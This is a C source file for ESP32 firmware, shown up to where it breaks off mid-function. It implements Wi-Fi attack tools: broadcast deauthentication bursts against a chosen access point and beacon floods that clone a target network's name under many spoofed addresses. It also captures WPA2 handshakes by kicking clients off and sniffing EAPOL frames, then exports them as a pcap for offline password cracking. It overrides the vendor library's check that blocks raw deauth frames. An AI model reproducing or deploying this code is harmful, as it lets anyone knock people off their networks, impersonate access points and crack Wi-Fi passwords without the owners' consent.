#include "wifi_tools.h"
#include "network_ctl.h"
#include "ui_unlocked.h"
#include "board_config.h"

#include "esp_log.h"
#include "esp_attr.h"
#include "esp_random.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/queue.h"
#include <string.h>
#include <stdio.h>

// ------------------------------------------------------------
// Raw 802.11 transmitter (esp_wifi_80211_tx): deauth bursts and
// beacon cloning, driven by a small worker task so the LVGL task
// never blocks. Frames are plain MPDUs (no radiotap, no FCS -
// the hardware appends it).
// ------------------------------------------------------------

static const char *TAG = "WIFITOOLS";

// The closed-source WiFi lib refuses to transmit raw deauth frames
// (subtype 0xC0) from esp_wifi_80211_tx() - it runs every raw frame
// through this weak sanity-check hook and drops the frame with
// "wifi: unsupport frame type: 0c0" (observed: exactly one error per
// attempted frame, 0 frames ever sent). Providing a strong definition
// overrides the weak one in libnet80211.a - the standard raw-injection
// bypass (wsl_bypasser). With it, ALL raw frames pass unchanged.
int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3)
{
    (void)arg; (void)arg2; (void)arg3;
    return 0;
}

#define DEAUTH_BURST_FRAMES  8    // frames per burst
#define DEAUTH_BURST_MS      100  // pause between bursts
#define BEACON_FRAME_MS      30   // pacing between clones
#define BEACON_REPEAT_MS     10   // pacing inside a clone's burst
#define BEACON_REPEATS       3    // frames per clone per cycle
#define BEACON_CYCLE_MS      100  // pause between cycles
#define BEACON_MAX_COPIES    64   // must match the count buttons in ui_pages.c

// Generic (novelty) SSIDs for the beacon tool.
static const char *s_generic_ssids[] = {
    "iPhone Hotspot",
    "M4NT1S",
    "Minecraft Server WiFi",
    "GTA VI Hotspot",
};
#define GENERIC_SSID_COUNT (sizeof(s_generic_ssids) / sizeof(s_generic_ssids[0]))

static TaskHandle_t s_task;
static volatile bool s_run;      // worker runs while set
// 0 = idle, 1 = deauth (single channel), 2 = ssid beacon, 3 = generic
// beacon, 4 = deauth (rotate across the target's channels), 5 = WPA2
// handshake capture (deauth bursts + promiscuous EAPOL sniffing).
static volatile int  s_mode;
// Acknowledgement flag: the worker clears it only after it has left the TX
// loop, let the last raw frame drain, and turned promiscuous mode off.
// Stop calls wait on it (bounded) so the radio is quiescent when they return.
static volatile bool s_worker_active;
static uint32_t s_frames_sent;

static uint8_t s_deauth_bssid[6];
static uint8_t s_deauth_channel;
// BSSID mode: every channel the target BSSID was seen on during the last
// scan. Each burst is sent on the next channel in the list, wrapping -
// clients that re-associate get caught on the following pass.
static uint8_t s_deauth_channels[14];
static int     s_deauth_nch;
static int     s_deauth_ch_idx;
static char    s_beacon_ssid[33];
static uint8_t s_beacon_channel;
static uint8_t s_beacon_copies = 1;
// SSID-clone mode: random base MAC for this run; each copy gets a unique
// BSSID derived from it. All copies sharing one BSSID makes every scanner
// aggregate them into a single AP - the count then looks ignored.
static uint8_t s_beacon_base_mac[6];
// SSID-clone mode: per-copy SSID variants. Phones' Wi-Fi lists collapse
// rows by SSID name, so 32 clones of the exact same name render as ONE
// entry no matter how many BSSIDs they carry. Copy 0 keeps the original
// name; every other copy gets one character swapped for a random
// alphanumeric ("BT-WPA3ZR" -> "BT-HPA3ZR"), fixed for the whole run so
// scanner entries don't churn between cycles.
#define BEACON_MAX_COPIES 64
static char    s_beacon_variant[BEACON_MAX_COPIES][33];
// Generic mode: one stable random MAC per predefined SSID for the whole
// run. A fresh MAC every cycle made the same SSID reappear as a new AP
// each pass, piling up ghost entries in scanner lists.
static uint8_t s_generic_macs[GENERIC_SSID_COUNT][6];
// Advertised password for the WPA2 clones. Beacons cannot carry a PSK -
// the frame only says "WPA2-PSK, CCMP" - so this exists purely in the
// console log (and only the log knows it).
static char    s_beacon_psk[13];

// ------------------------------------------------------------
// Handshake capture (mode 5): listens for EAPOL key frames of the
// targeted BSSID while deauth bursts push clients into a fresh
// 4-way handshake. Completes on M1+M2 or M2+M3 from any client,
// then stops itself - deauth included.
// ------------------------------------------------------------
#define HND_MAX_CLIENTS  8
#define HND_LISTEN_MS    900   // per channel, after each deauth burst
#define HND_FRAME_CAP    264   // full 802.11 frame kept for export
typedef struct {
    uint8_t mac[6];   // client MAC
    uint8_t msg;      // EAPOL key message number 1..4
    uint8_t len;      // raw frame length
    uint8_t frame[HND_FRAME_CAP];  // full frame as received
} hnd_rx_t;
typedef struct {
    uint8_t mac[6];
    bool m1, m2, m3, m4;
    // Last raw frame seen of each message, for the pcap export. M1+M2
    // (or M2+M3) of the completing client is what hashcat/aircrack
    // consume - the flags alone are useless without the bytes.
    uint8_t f1[HND_FRAME_CAP]; uint8_t n1;
    uint8_t f2[HND_FRAME_CAP]; uint8_t n2;
    uint8_t f3[HND_FRAME_CAP]; uint8_t n3;
    uint8_t f4[HND_FRAME_CAP]; uint8_t n4;
} hnd_client_t;
static QueueHandle_t s_hnd_queue;
static uint8_t s_hnd_bssid[6];
static uint8_t s_hnd_channels[14];
static int     s_hnd_nch;
static int     s_hnd_ch_idx;
static hnd_client_t s_hnd_clients[HND_MAX_CLIENTS] EXT_RAM_BSS_ATTR;
static int     s_hnd_nclients;
static volatile bool s_hnd_captured;
static char    s_hnd_client_str[18];
static char    s_hnd_pair[8];
static char    s_hnd_ssid[33];
static wifi_tools_hnd_capture_cb_t s_hnd_capture_cb;
// The captured pair, ready for pcap export (frames as received).
// PSRAM: ~9 KB of capture state that would otherwise squeeze the
// internal heap the LCD's DMA bounce allocation depends on.
static uint8_t s_hnd_exp_a[HND_FRAME_CAP] EXT_RAM_BSS_ATTR; static int s_hnd_exp_a_len;
static uint8_t s_hnd_exp_b[HND_FRAME_CAP] EXT_RAM_BSS_ATTR; static int s_hnd_exp_b_len;

bool wifi_tools_deauth_active(void) { return s_mode == 1 || s_mode == 4; }
bool wifi_tools_beacon_active(void) { return s_mode == 2 || s_mode == 3; }
uint32_t wifi_tools_frames_sent(void) { return s_frames_sent; }

// Count a transmitted frame or log a rejected one (throttled - bursts
// would otherwise flood the console).
static void tx_count(esp_err_t tx_rc)
{
    if (tx_rc == ESP_OK) {
        s_frames_sent++;
        return;
    }
    static int s_err_count;
    if (s_err_count++ % 16 == 0) {
        ESP_LOGW(TAG, "esp_wifi_80211_tx failed: %s", esp_err_to_name(tx_rc));
    }
}

// ------------------------------------------------------------
// Handshake capture: promiscuous EAPOL sniffer
// ------------------------------------------------------------

// Promiscuous RX callback (runs in the WiFi task context - keep it
// short). Filters data frames of the target BSSID carrying EAPOL
// (LLC/SNAP ethertype 0x888E), classifies the 4-way-handshake message
// number from the Key Information field and queues it for the worker.
static void hnd_rx_cb(void *arg, wifi_promiscuous_pkt_type_t type)
{
    (void)arg;
    if (type != WIFI_PKT_DATA || s_mode != 5 || !s_run ||
        s_hnd_queue == NULL) {
        return;
    }
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)arg;
    const uint8_t *f = pkt->payload;
    int len = pkt->rx_ctrl.sig_len;
    if (len < 32) {
        return;
    }
    uint8_t sub = (uint8_t)((f[0] >> 4) & 0x0F);
    bool qos = sub >= 8 && sub <= 11;      // QoS data subtypes carry +2 bytes
    if (!((sub <= 3) || qos)) {            // 4..7 are null/CF frames, no body
        return;
    }
    bool to_ds   = (f[1] & 0x01) != 0;
    bool from_ds = (f[1] & 0x02) != 0;
    if (to_ds && from_ds) {                // WDS/mesh 4-address frame
        return;
    }
    // BSSID: addr1 on toDS (client->AP), addr2 on fromDS (AP->client).
    const uint8_t *bssid = to_ds ? f + 4 : f + 10;
    if (memcmp(bssid, s_hnd_bssid, 6) != 0) {
        return;
    }
    // Client: the non-AP end. toDS: addr2 is the transmitter (client).
    const uint8_t *client = to_ds ? f + 10 : f + 4;

    int mac_len = 24 + (qos ? 2 : 0);
    const uint8_t *llc = f + mac_len;
    int body_len = len - mac_len;
    if (body_len < 16 ||
        llc[0] != 0xAA || llc[1] != 0xAA || llc[2] != 0x03 ||
        llc[6] != 0x88 || llc[7] != 0x8E) {
        return;                            // not EAPOL
    }
    const uint8_t *eap = llc + 8;          // EAPOL header
    if (eap[1] != 3) {                     // packet type: EAPOL-Key only
        return;
    }
    const uint8_t *key = eap + 4;          // body: descriptor type, key info..
    uint16_t info = (uint16_t)((key[1] << 8) | key[2]);
    bool ack    = (info & 0x0080) != 0;    // Key ACK
    bool mic    = (info & 0x0100) != 0;    // Key MIC
    bool secure = (info & 0x0200) != 0;    // Key Secure
    uint8_t msg;
    if (ack && !mic) {
        msg = 1;                           // M1: ANonce, no MIC
    } else if (ack && mic) {
        msg = 3;                           // M3: MIC + ACK
    } else if (mic && !secure) {
        msg = 2;                           // M2: SNonce + MIC
    } else {
        msg = 4;                           // M4: MIC + Secure
    }

    hnd_rx_t ev;
    memcpy(ev.mac, client, 6);
    ev.msg = msg;
    ev.len = (uint8_t)(len > HND_FRAME_CAP ? HND_FRAME_CAP : len);
    memcpy(ev.frame, f, ev.len);
    xQueueSend(s_hnd_queue, &ev, 0);
}

// Record a queued EAPOL message against its client and check for a
// complete handshake (M1+M2 or M2+M3 - both are crackable pairs).
static void hnd_process(const hnd_rx_t *ev)
{
    hnd_client_t *c = NULL;
    for (int i = 0; i < s_hnd_nclients; i++) {
        if (memcmp(s_hnd_clients[i].mac, ev->mac, 6) == 0) {
            c = &s_hnd_clients[i];
            break;
        }
    }
    if (c == NULL) {
        if (s_hnd_nclients >= HND_MAX_CLIENTS) {
            return;
        }
        c = &s_hnd_clients[s_hnd_nclients++];
        memset(c, 0, sizeof(*c));
        memcpy(c->mac, ev->mac, 6);
    }
    switch (ev->msg) {
    case 1: c->m1 = true; break;
    case 2: c->m2 = true; break;
    case 3: c->m3 = true; break;
    case 4: c->m4 = true; break;
    }
    // Keep the newest frame of each message so the exported pair always
    // belongs to the most recent association attempt of this client.
    uint8_t *slot = ev->msg == 1 ? c->f1 : ev->msg == 2 ? c->f2 :
                    ev->msg == 3 ? c->f3 : c->f4;
    uint8_t *nslot = ev->msg == 1 ? &c->n1 : ev->msg == 2 ? &c->n2 :
                     ev->msg == 3 ? &c->n3 : &c->n4;
    memcpy(slot, ev->frame, ev->len);
    *nslot = ev->len;
    if (s_hnd_captured) {
        return;
    }
    const char *pair = NULL;
    if (c->m1 && c->m2) {
        pair = "M1+M2";
    } else if (c->m2 && c->m3) {
        pair = "M2+M3";
    }
    if (pair == NULL) {
        return;
    }
    s_hnd_captured = true;
    // Snapshot the crackable pair for the pcap export. Both hashcat
    // (-m 22000 via hcxpcapngtool) and aircrack-ng accept M2+M3 too:
    // M3 carries the same ANonce as M1.
    if (c->m1 && c->m2) {
        memcpy(s_hnd_exp_a, c->f1, c->n1); s_hnd_exp_a_len = c->n1;
        memcpy(s_hnd_exp_b, c->f2, c->n2); s_hnd_exp_b_len = c->n2;
    } else {
        memcpy(s_hnd_exp_a, c->f2, c->n2); s_hnd_exp_a_len = c->n2;
        memcpy(s_hnd_exp_b, c->f3, c->n3); s_hnd_exp_b_len = c->n3;
    }
    snprintf(s_hnd_pair, sizeof(s_hnd_pair), "%s", pair);
    snprintf(s_hnd_client_str, sizeof(s_hnd_client_str),
             "%02X:%02X:%02X:%02X:%02X:%02X",
             ev->mac[0], ev->mac[1], ev->mac[2],
             ev->mac[3], ev->mac[4], ev->mac[5]);
    // Ends both the deauth bursts and the capture: the worker sees
    // s_run clear and shuts the radio back down.
    s_run = false;
    if (s_hnd_capture_cb) {
        s_hnd_capture_cb(s_hnd_ssid, s_hnd_client_str, pair);
    }
    ui_log_append("Handshake: %s captured from client %s (%s)",
                  s_hnd_ssid, s_hnd_client_str, pair);
}

// ------------------------------------------------------------
// Frame builders
// ------------------------------------------------------------

// Deauth, broadcast destination = every associated client of the AP.
static size_t build_deauth(uint8_t *buf, const uint8_t bssid[6])
{
    static const uint8_t bc[6] = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
    buf[0] = 0xC0; buf[1] = 0x00;      // FC: mgmt, subtype 12 (deauth)
    buf[2] = 0x00; buf[3] = 0x00;      // duration
    memcpy(buf + 4, bc, 6);            // addr1: destination (clients)
    memcpy(buf + 10, bssid, 6);        // addr2: source (the AP)
    memcpy(buf + 16, bssid, 6);        // addr3: BSSID
    buf[22] = 0x00; buf[23] = 0x00;    // sequence control
    buf[24] = 0x07; buf[25] = 0x00;    // reason: class 3 from nonassociated
    return 26;
}

// Beacon announcing `ssid` from `src` on `channel`. With `wpa2` set the
// frame advertises WPA2-PSK (RSN IE, CCMP pair/group ciphers); without it
// the AP is open. The capability word's Privacy bit (0x0010) must match:
// privacy set with no RSN IE is classified as WEP by client stacks, which
// is exactly what the old fixed capability 0x0411 produced.
static size_t build_beacon(uint8_t *buf, const char *ssid, uint8_t channel,
                           const uint8_t src[6], bool wpa2)
{
    size_t ssid_len = strlen(ssid);
    if (ssid_len > 32) {
        ssid_len = 32;
    }
    size_t i = 0;
    buf[i++] = 0x80; buf[i++] = 0x00;  // FC: mgmt, subtype 8 (beacon)
    buf[i++] = 0x00; buf[i++] = 0x00;  // duration
    memset(buf + i, 0xFF, 6); i += 6;  // addr1: broadcast
    memcpy(buf + i, src, 6); i += 6;   // addr2: transmitter
    memcpy(buf + i, src, 6); i += 6;   // addr3: BSSID
    buf[i++] = 0x00; buf[i++] = 0x00;  // sequence control
    memset(buf + i, 0, 8); i += 8;     // timestamp
    buf[i++] = 0x64; buf[i++] = 0x00;  // beacon interval: 100 TUs
    buf[i++] = wpa2 ? 0x11 : 0x01;     // capability low: ESS (+privacy if WPA2)
    buf[i++] = 0x04;                   // capability high: short preamble
    // SSID IE
    buf[i++] = 0x00; buf[i++] = (uint8_t)ssid_len;
    memcpy(buf + i, ssid, ssid_len); i += ssid_len;
    // Supported rates IE (1, 2, 5.5, 11, 6, 12, 24 Mbps)
    static const uint8_t rates[] = { 0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x0C, 0x18, 0x30, 0x60 };
    memcpy(buf + i, rates, sizeof(rates)); i += sizeof(rates);
    // DS parameter set: channel
    buf[i++] = 0x03; buf[i++] = 0x01; buf[i++] = channel;
    if (wpa2) {
        // RSN IE: WPA2-PSK, CCMP group + pairwise, no PMF.
        static const uint8_t rsn[] = {
            0x30, 0x14,              // element id, length (20)
            0x01, 0x00,              // RSN version 1
            0x00, 0x0F, 0xAC, 0x04,  // group cipher: CCMP-128
            0x01, 0x00,              // 1 pairwise cipher
            0x00, 0x0F, 0xAC, 0x04,  // pairwise cipher: CCMP-128
            0x01, 0x00,              // 1 AKM suite
            0x00, 0x0F, 0xAC, 0x02,  // AKM: PSK
            0x00, 0x00,              // RSN capabilities: none
        };
        memcpy(buf + i, rsn, sizeof(rsn)); i += sizeof(rsn);
    }
    return i;
}

// ------------------------------------------------------------
// Worker
// ------------------------------------------------------------

static void wifi_tools_task(void *arg)
{
    (void)arg;
    uint8_t buf[196];
    bool promisc = false;

    for (;;) {
        if (!s_run) {
            if (promisc) {
                // Give the last raw frame time to drain before tearing the
                // sniffer mode down. Disabling promiscuous mode while a
                // beacon/deauth is still in flight wedges the driver
                // (watch freezes with no panic output and only recovers on
                // a power cycle).
                vTaskDelay(pdMS_TO_TICKS(BEACON_CYCLE_MS));
                esp_wifi_set_promiscuous(false);
                promisc = false;
            }
            s_worker_active = false;
            vTaskDelay(pdMS_TO_TICKS(200));
            continue;
        }

        s_worker_active = true;

        if (!promisc) {
            esp_wifi_set_promiscuous(true);
            promisc = true;
        }

        if (s_mode == 1) {
            esp_wifi_set_channel(s_deauth_channel, WIFI_SECOND_CHAN_NONE);
            size_t len = build_deauth(buf, s_deauth_bssid);
            for (int i = 0; i < DEAUTH_BURST_FRAMES && s_run; i++) {
                tx_count(esp_wifi_80211_tx(WIFI_IF_STA, buf, (int)len, false));
                vTaskDelay(pdMS_TO_TICKS(2));
            }
            vTaskDelay(pdMS_TO_TICKS(DEAUTH_BURST_MS));
        } else if (s_mode == 4) {
            // BSSID mode: one burst per channel, rotating through every
            // channel the target BSSID was seen on. An AP reachable on
            // several channels (or a client that roams between them) is
            // hit on each in turn; hopping every frame would waste most
            // of them - the radio needs the ~2 ms settle after
            // esp_wifi_set_channel before frames go out cleanly.
            int nch = s_deauth_nch > 0 ? s_deauth_nch : 1;
            uint8_t ch = s_deauth_channels[s_deauth_ch_idx % nch];
            s_deauth_ch_idx = (s_deauth_ch_idx + 1) % nch;
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            size_t len = build_deauth(buf, s_deauth_bssid);
            for (int i = 0; i < DEAUTH_BURST_FRAMES && s_run; i++) {
                tx_count(esp_wifi_80211_tx(WIFI_IF_STA, buf, (int)len, false));
                vTaskDelay(pdMS_TO_TICKS(2));
            }
            vTaskDelay(pdMS_TO_TICKS(DEAUTH_BURST_MS));
        } else if (s_mode == 5) {
            // Handshake capture: one channel pass = deauth burst to kick
            // the clients off, then a quiet listen window on the same
            // channel for their fresh 4-way handshake. Completing a
            // handshake clears s_run (see hnd_process), which ends both
            // the bursts and the capture on this pass.
            int nch = s_hnd_nch > 0 ? s_hnd_nch : 1;
            uint8_t ch = s_hnd_channels[s_hnd_ch_idx % nch];
            s_hnd_ch_idx = (s_hnd_ch_idx + 1) % nch;
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            size_t len = build_deauth(buf, s_hnd_bssid);
            for (int i = 0; i < DEAUTH_BURST_FRAMES && s_run; i++) {
                tx_count(esp_wifi_80211_tx(WIFI_IF_STA, buf, (int)len, false));
                vTaskDelay(pdMS_TO_TICKS(2));
            }
            vTaskDelay(pdMS_TO_TICKS(DEAUTH_BURST_MS));
            int listened = 0;
            while (s_run && listened < HND_LISTEN_MS) {
                hnd_rx_t ev;
                while (xQueueReceive(s_hnd_queue, &ev, 0) == pdTRUE) {
                    hnd_process(&ev);
                }
                vTaskDelay(pdMS_TO_TICKS(20));
                listened += 20;
            }
        } else if (s_mode == 2) {
            // SSID clone: `copies` distinct BSSIDs announcing the same
            // SSID, so scanners list them as separate APs. Raw TX only -
            // nothing answers probes or association requests, so the
            // clones can never carry traffic.
            esp_wifi_set_channel(s_beacon_channel, WIFI_SECOND_CHAN_NONE);
            for (int c = 0; c < s_beacon_copies && s_run; c++) {
                uint8_t src[6];
                memcpy(src, s_beacon_base_mac, sizeof(src));
                src[5] = (uint8_t)(src[5] + c);  // unique BSSID per copy
                size_t len = build_beacon(buf, s_beacon_variant[c],
                                          s_beacon_channel, src, true);
                tx_count(esp_wifi_80211_tx(WIFI_IF_STA, buf, (int)len, false));
                vTaskDelay(pdMS_TO_TICKS(BEACON_FRAME_MS));
            }
            vTaskDelay(pdMS_TO_TICKS(BEACON_CYCLE_MS));
        } else if (s_mode == 3) {
            // Generic: predefined SSIDs, one stable random MAC per SSID for
            // the whole run. Park the radio on the announced channel so
            // phones scanning ch1 actually hear the beacons (the DS IE
            // alone is not enough - the transmitter must be on that
            // channel too). Open networks, no auth IEs.
            esp_wifi_set_channel(s_beacon_channel, WIFI_SECOND_CHAN_NONE);
            for (size_t i = 0; i < GENERIC_SSID_COUNT && s_run; i++) {
                size_t len = build_beacon(buf, s_generic_ssids[i],
                                          s_beacon_channel,
                                          s_generic_macs[i], false);
                for (int c = 0; c < s_beacon_copies && s_run; c++) {
                    tx_count(esp_wifi_80211_tx(WIFI_IF_STA, buf, (int)len, false));
                    vTaskDelay(pdMS_TO_TICKS(BEACON_FRAME_MS));
                }
            }
            vTaskDelay(pdMS_TO_TICKS(BEACON_CYCLE_MS));
        } else {
            s_run = false;
        }
    }
}

// ------------------------------------------------------------
// Public API
// ------------------------------------------------------------

static esp_err_t tools_start(int mode, const uint8_t bssid[6], uint8_t channel)
{
    // esp_wifi_get_mode(NULL) always returns ESP_ERR_INVALID_ARG, so the
    // old check silently blocked every start. Ask the network controller
    // whether the radio is actually up instead.
    if (!network_wifi_is_active()) {
        return ESP_ERR_INVALID_STATE;
    }
    // A scan in progress holds driver locks that esp_wifi_set_promiscuous /
    // esp_wifi_set_channel / esp_wifi_80211_tx also need; starting raw TX
    // while a scan was running deadlocked the driver (watch frozen until
    // power cycle). Cancel any scan first.
    esp_wifi_scan_stop();
    if (s_task == NULL) {
        if (xTaskCreate(wifi_tools_task, "wifitools", 6144, NULL, 3, &s_task) != pdPASS) {
            return ESP_ERR_NO_MEM;
        }
    }
    s_mode = mode;
    s_run = true;
    if (mode == 1 && bssid) {
        memcpy(s_deauth_bssid, bssid, 6);
        s_deauth_channel = channel;
    }
    ESP_LOGI(TAG, "started mode %d (frames sent so far: %lu)",
             mode, (unsigned long)s_frames_sent);
    return ESP_OK;
}

esp_err_t wifi_tools_deauth_start(const uint8_t bssid[6], uint8_t channel)
{
    if (bssid == NULL || channel < 1 || channel > 13) {
        return ESP_ERR_INVALID_ARG;
    }
    return tools_start(1, bssid, channel);
}

// BSSID mode: deauth `bssid` with bursts rotating across `channels`
// (every channel the AP was seen on in the last scan). The channel list
// is copied BEFORE the worker is started: tools_start() sets s_run/s_mode
// and the worker picks the new config up on its very next loop pass.
esp_err_t wifi_tools_deauth_start_multichannel(const uint8_t bssid[6],
                                               const uint8_t *channels, int nch)
{
    if (bssid == NULL || channels == NULL || nch < 1 || nch > 14) {
        return ESP_ERR_INVALID_ARG;
    }
    for (int i = 0; i < nch; i++) {
        if (channels[i] < 1 || channels[i] > 13) {
            return ESP_ERR_INVALID_ARG;
        }
    }
    memcpy(s_deauth_channels, channels, (size_t)nch);
    s_deauth_nch = nch;
    s_deauth_ch_idx = 0;
    return tools_start(4, bssid, channels[0]);
}

// ------------------------------------------------------------
// Handshake capture (mode 5)
// ------------------------------------------------------------

static void tools_stop(int mode);

bool wifi_tools_hnd_active(void) { return s_mode == 5; }
bool wifi_tools_hnd_captured(void) { return s_hnd_captured; }
int  wifi_tools_hnd_clients(void) { return s_hnd_nclients; }

void wifi_tools_hnd_client(char out[18])
{
    snprintf(out, 18, "%s", s_hnd_captured ? s_hnd_client_str : "");
}

void wifi_tools_hnd_ssid(char out[33])
{
    snprintf(out, 33, "%s", s_hnd_captured ? s_hnd_ssid : "");
}

const char *wifi_tools_hnd_pair(void)
{
    return s_hnd_captured ? s_hnd_pair : "";
}

void wifi_tools_hnd_set_capture_cb(wifi_tools_hnd_capture_cb_t cb)
{
    s_hnd_capture_cb = cb;
}

// Classic pcap file holding the two captured EAPOL frames (radiotap
// encapsulation, LINKTYPE_IEEE802_11_RADIOTAP). Directly readable by
// aircrack-ng and by hcxpcapngtool -> hashcat -m 22000. Returns the
// total byte count, or 0 when no handshake is held.
size_t wifi_tools_hnd_pcap(uint8_t *out, size_t cap)
{
    if (out == NULL || !s_hnd_captured ||
        s_hnd_exp_a_len == 0 || s_hnd_exp_b_len == 0) {
        return 0;
    }
    static const uint8_t pcap_hdr[24] = {
        0xd4, 0xc3, 0xb2, 0xa1,   // magic (little-endian)
        0x02, 0x00, 0x04, 0x00,   // version 2.4
        0x00, 0x00, 0x00, 0x00,   // thiszone
        0x00, 0x00, 0x00, 0x00,   // sigfigs
        0xff, 0xff, 0x00, 0x00,   // snaplen 65535
        0x7f, 0x00, 0x00, 0x00,   // linktype 127: radiotap 802.11
    };
    // Minimal radiotap header: no fields present, 8 bytes total.
    static const uint8_t radiotap[8] = {
        0x00, 0x00, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    size_t off = 0;
    if (cap < sizeof(pcap_hdr)) {
        return 0;
    }
    memcpy(out, pcap_hdr, sizeof(pcap_hdr));
    off += sizeof(pcap_hdr);

    const uint8_t *frames[2] = { s_hnd_exp_a, s_hnd_exp_b };
    const int lens[2] = { s_hnd_exp_a_len, s_hnd_exp_b_len };
    for (int i = 0; i < 2; i++) {
        size_t incl = sizeof(radiotap) + (size_t)lens[i];
        if (cap - off < 16 + incl) {
            return 0;
        }
        uint32_t rec[4] = { 0, 0, (uint32_t)incl, (uint32_t)incl };
        memcpy(out + off, rec, sizeof(rec));
        off += sizeof(rec);
        memcpy(out + off, radiotap, sizeof(radiotap));
        off += sizeof(radiotap);
        memcpy(out + off, frames[i], (size_t)lens[i]);
        off += (size_t)lens[i];
    }
    return off;
}

// Start capturing a WPA2 4-way handshake for `bssid`: deauth bursts on
// every channel the AP was seen on push associated clients into a fresh
// handshake; the promiscuous sniffer collects the EAPOL key frames.
// Self-stops (deauth included) on the first complete handshake.
esp_err_t wifi_tools_hnd_start(const uint8_t bssid[6],
                               const uint8_t *channels, int nch,
                               const char *ssid)
{
    if (bssid == NULL || channels == NULL || nch < 1 || nch > 14) {
        return ESP_ERR_INVALID_ARG;
    }
    for (int i = 0; i < nch; i++) {
        if (channels[i] < 1 || channels[i] > 13) {
            return ESP_ERR_INVALID_ARG;
        }
    }
    if (!network_wifi_is_active()) {
        return ESP_ERR_INVALID_STATE;
    }
    memcpy(s_hnd_bssid, bssid, 6);
    memcpy(s_hnd_channels, channels, (size_t)nch);
    s_hnd_nch = nch;
    s_hnd_ch_idx = 0;
    s_hnd_captured = false;
    s_hnd_client_str[0] = '\0';
    s_hnd_pair[0] = '\0';
    s_hnd_nclients = 0;
    if (ssid) {
        snprintf(s_hnd_ssid, sizeof(s_hnd_ssid), "%.32s", ssid);
    } else {
        s_hnd_ssid[0] = '\0';
    }
    if (s_hnd_queue == NULL) {
        s_hnd_queue = xQueueCreate(32, sizeof(hnd_rx_t));
        if (s_hnd_queue == NULL) {
            return ESP_ERR_NO_MEM;
        }
    }
    xQueueReset(s_hnd_queue);
    // Registered before the worker turns promiscuous mode on; it stays
    // registered afterwards but only acts while mode 5 is running.
    esp_wifi_set_promiscuous_rx_cb(hnd_rx_cb);
    return tools_start(5, bssid, channels[0]);
}

void wifi_tools_hnd_stop(void)
{
    tools_stop(5);
}

// Fresh random MAC, locally administered (bit 0 of byte 0 clear = unicast,
// bit 1 set) so the clones never collide with a real vendor OUI.
static void random_local_mac(uint8_t mac[6])
{
    esp_fill_random(mac, 6);
    mac[0] = (uint8_t)((mac[0] & 0x3F) | 0x02);
}

// Random 12-character alphanumeric password for the WPA2 clone adverts.
static void random_psk(char psk[13])
{
    static const char alphabet[] =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    uint8_t raw[12];
    esp_fill_random(raw, sizeof(raw));
    for (size_t i = 0; i < sizeof(raw); i++) {
        psk[i] = alphabet[raw[i] % (sizeof(alphabet) - 1)];
    }
    psk[sizeof(raw)] = '\0';
}

// Fill `variants` with `copies` near-identical spellings of `ssid`:
// variant 0 is the original, every other one has exactly one character
// swapped for a random alphanumeric distinct from the original at that
// position ("BT-WPA3ZR" -> "BT-HPA3ZR"). Fixed for the whole run so the
// entries in scanner lists stay stable.
static void make_ssid_variants(const char *ssid, uint8_t copies)
{
    static const char alphabet[] =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    size_t len = strlen(ssid);
    if (len > 32) {
        len = 32;
    }
    snprintf(s_beacon_variant[0], sizeof(s_beacon_variant[0]), "%s", ssid);
    for (int c = 1; c < copies && c < BEACON_MAX_COPIES; c++) {
        snprintf(s_beacon_variant[c], sizeof(s_beacon_variant[c]),
                 "%s", ssid);
        if (len == 0) {
            continue;
        }
        uint8_t raw[2];
        esp_fill_random(raw, sizeof(raw));
        size_t pos = raw[0] % len;
        char repl;
        do {
            repl = alphabet[esp_random() % (sizeof(alphabet) - 1)];
        } while (repl == s_beacon_variant[c][pos]);
        s_beacon_variant[c][pos] = repl;
    }
}

esp_err_t wifi_tools_beacon_start_ssid(const char *ssid, uint8_t channel,
                                       uint8_t copies)
{
    if (ssid == NULL || ssid[0] == '\0' || channel < 1 || channel > 13) {
        return ESP_ERR_INVALID_ARG;
    }
    snprintf(s_beacon_ssid, sizeof(s_beacon_ssid), "%s", ssid);
    s_beacon_channel = channel;
    s_beacon_copies = copies ? copies : 1;
    if (s_beacon_copies > BEACON_MAX_COPIES) {
        s_beacon_copies = BEACON_MAX_COPIES;
    }
    random_local_mac(s_beacon_base_mac);
    random_psk(s_beacon_psk);
    make_ssid_variants(s_beacon_ssid, s_beacon_copies);
    esp_err_t err = tools_start(2, NULL, channel);
    if (err == ESP_OK) {
        ui_log_append("Beacon: '%s' +%u variants ch%u WPA2-PSK '%s'",
                      s_beacon_ssid, s_beacon_copies - 1, channel,
                      s_beacon_psk);
    } else {
        ui_log_append("Beacon: Wi-Fi is off - turn it on first");
    }
    return err;
}

esp_err_t wifi_tools_beacon_start_generic(uint8_t copies)
{
    s_beacon_channel = 1; // channel 1 has the widest client coverage
    s_beacon_copies = copies ? copies : 1;
    for (size_t i = 0; i < GENERIC_SSID_COUNT; i++) {
        random_local_mac(s_generic_macs[i]);
    }
    esp_err_t err = tools_start(3, NULL, s_beacon_channel);
    if (err != ESP_OK) {
        ui_log_append("Beacon: Wi-Fi is off - turn it on first");
    }
    return err;
}

static void tools_stop(int mode)
{
    if (s_mode == mode) {
        s_mode = 0;
        s_run = false;
        // Wait (bounded) until the worker has left the TX loop, drained the
        // last raw frame and turned promiscuous mode off. Returning earlier
        // let the next Wi-Fi call (scan, connect, Wi-Fi off, driver
        // de-init) race the still-quiescing worker and deadlock the driver -
        // the same lock contention the scan guard in tools_start works
        // around, observed as a total watch freeze until power cycle.
        int waited_ms = 0;
        while (s_worker_active && waited_ms < 1000) {
            vTaskDelay(pdMS_TO_TICKS(20));
            waited_ms += 20;
        }
        ESP_LOGI(TAG, "stopped (total frames: %lu)",
                 (unsigned long)s_frames_sent);
    }
}

void wifi_tools_deauth_stop(void)
{
    tools_stop(1);
    tools_stop(4);
}
void wifi_tools_beacon_stop(void)
{
    // Stop both beacon flavours - the generic set runs as mode 3 and
    // was previously unstoppable (its Stop button silently did nothing).
